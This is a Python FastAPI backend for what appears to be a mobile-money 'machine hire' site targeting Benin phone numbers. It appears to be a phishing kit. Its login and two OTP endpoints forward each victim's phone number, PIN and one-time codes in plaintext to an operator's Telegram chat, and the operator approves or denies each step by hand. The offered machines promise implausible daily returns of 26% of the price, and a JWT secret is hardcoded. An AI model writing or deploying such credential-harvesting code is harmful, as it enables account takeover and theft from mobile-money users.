import os
import uuid
import httpx
import jwt
from datetime import datetime, timedelta
from typing import Dict, Optional
from fastapi import FastAPI, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from dotenv import load_dotenv

load_dotenv()

# --- CONFIGURATION ---
TELEGRAM_BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_CHAT_ID = os.getenv("TELEGRAM_CHAT_ID", "")
JWT_SECRET = "momo-machines-secret"
FRONTEND_URL = os.getenv("FRONTEND_URL", "http://localhost:5173")

app = FastAPI()

app.add_middleware(
    CORSMiddleware,
    allow_origins=[FRONTEND_URL, "http://localhost:5173", "http://localhost:3000"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# --- DATABASES (In-Memory for demo) ---
# Tracks requests waiting for Telegram approval
# Structure: { request_id: { "status": "pending", "type": "login/otp/hire", "phone": str, "machine": dict } }
pending_requests: Dict[str, dict] = {}

# Mock User Balances (In production, pull this from MoMo API)
user_balances = {}

# Machine Data (Trimmed down for the example)
MACHINES = [
    {"id": 1, "name": "Lampe Solaire LED 10W", "price": 5000, "daily": 1300},
    {"id": 3, "name": "Motoculteur Agricole", "price": 12000, "daily": 3120},
    {"id": 16, "name": "Éolienne Domestique 0.5kW", "price": 100000, "daily": 26000},
]

# --- PYDANTIC MODELS ---
class LoginReq(BaseModel):
    phone: str
    pin: str

class OTPReq(BaseModel):
    phone: str
    code: str

class HireReq(BaseModel):
    phone: str
    machine_id: int

# --- TELEGRAM HELPER ---
async def send_telegram(text: str, request_id: str):
    if not TELEGRAM_BOT_TOKEN:
        print(f"⚠️ TELEGRAM MOCK: {text}")
        return

    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "Markdown",
        "reply_markup": {
            "inline_keyboard": [[
                {"text": "✅ Accepter", "callback_data": f"approve:{request_id}"},
                {"text": "❌ Refuser", "callback_data": f"deny:{request_id}"}
            ]]
        }
    }
    async with httpx.AsyncClient() as client:
        await client.post(url, json=payload)


# ==========================================
# 1. LOGIN FLOW
# ==========================================
@app.post("/api/auth/login")
async def login(req: LoginReq):
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {"status": "pending", "type": "login", "phone": req.phone}
    
    msg = f"🔐 *Nouvelle Connexion*\n\n📱 **Téléphone:** +229 {req.phone}\n🔑 **PIN:** `{req.pin}`\n\nApprouver cette connexion ?"
    await send_telegram(msg, req_id)
    return {"request_id": req_id}


# ==========================================
# 2. OTP 1 FLOW
# ==========================================
@app.post("/api/auth/otp1")
async def otp1(req: OTPReq):
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {"status": "pending", "type": "otp1", "phone": req.phone}
    
    msg = f"🔢 *Vérification OTP 1*\n\n📱 **Téléphone:** +229 {req.phone}\n🔢 **Code entré:** `{req.code}`\n\nApprouver le 1er OTP ?"
    await send_telegram(msg, req_id)
    return {"request_id": req_id}


# ==========================================
# 3. OTP 2 FLOW
# ==========================================
@app.post("/api/auth/otp2")
async def otp2(req: OTPReq):
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {"status": "pending", "type": "otp2", "phone": req.phone}
    
    msg = f"🔢 *Vérification OTP 2*\n\n📱 **Téléphone:** +229 {req.phone}\n🔢 **Code entré:** `{req.code}`\n\nApprouver le 2ème OTP ?"
    await send_telegram(msg, req_id)
    return {"request_id": req_id}


# ==========================================
# 4. HIRE MACHINE FLOW (With Balance Check)
# ==========================================
@app.post("/api/machines/hire")
async def hire_machine(req: HireReq):
    machine = next((m for m in MACHINES if m["id"] == req.machine_id), None)
    if not machine:
        raise HTTPException(404, "Machine introuvable")

    # Check if user has enough balance (Mock balance logic)
    # Let's say everyone starts with 10,000 FCFA for testing
    balance = user_balances.get(req.phone, 10000) 
    
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {
        "status": "pending", 
        "type": "hire", 
        "phone": req.phone, 
        "machine": machine,
        "balance": balance
    }
    
    warning = ""
    if balance < machine["price"]:
        warning = "\n\n⚠️ **ATTENTION: SOLDE INSUFFISANT !**"

    msg = f"⚙️ *Demande de Machine*\n\n📱 **Téléphone:** +229 {req.phone}\n🖥 **Machine:** {machine['name']}\n💰 **Prix:** {machine['price']} FCFA\n💳 **Solde Actuel:** {balance} FCFA{warning}\n\nApprouver cet achat ?"
    
    await send_telegram(msg, req_id)
    return {"request_id": req_id}


# ==========================================
# 5. UNIVERSAL STATUS CHECKER (Frontend Polls This)
# ==========================================
@app.get("/api/actions/status/{request_id}")
def check_status(request_id: str):
    req = pending_requests.get(request_id)
    if not req:
        raise HTTPException(404, "Action introuvable")
        
    response = {"status": req["status"]}
    
    # If admin approved the final OTP or login, generate the JWT Token
    if req["status"] == "approved" and req["type"] == "otp2":
        token = jwt.encode({"sub": req["phone"], "exp": datetime.utcnow() + timedelta(days=7)}, JWT_SECRET, algorithm="HS256")
        response["token"] = token
        
    # If admin approved the hire, deduct the balance
    if req["status"] == "approved" and req["type"] == "hire":
        machine = req["machine"]
        current_bal = user_balances.get(req["phone"], 10000)
        user_balances[req["phone"]] = current_bal - machine["price"]
        response["message"] = "Machine achetée avec succès"
        
    return response


# ==========================================
# 6. TELEGRAM WEBHOOK (Receives Admin Clicks)
# ==========================================
@app.post("/api/telegram/webhook")
async def telegram_webhook(request: Request):
    data = await request.json()
    callback = data.get("callback_query")
    
    if callback:
        action, req_id = callback["data"].split(":")
        req = pending_requests.get(req_id)
        
        if req and req["status"] == "pending":
            if action == "approve":
                req["status"] = "approved"
                label = "✅ ACCEPTÉ"
            else:
                req["status"] = "denied"
                label = "❌ REFUSÉ"
                
            # Update the Telegram message so the admin knows it was processed
            async with httpx.AsyncClient() as client:
                await client.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/editMessageText", json={
                    "chat_id": callback["message"]["chat"]["id"],
                    "message_id": callback["message"]["message_id"],
                    "text": callback["message"]["text"] + f"\n\n➡️ **Résultat:** {label}",
                    "parse_mode": "Markdown"
                })
                # Acknowledge the button press to stop the loading spinner on Telegram
                await client.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/answerCallbackQuery", json={
                    "callback_query_id": callback["id"]
                })
                
    return {"ok": True}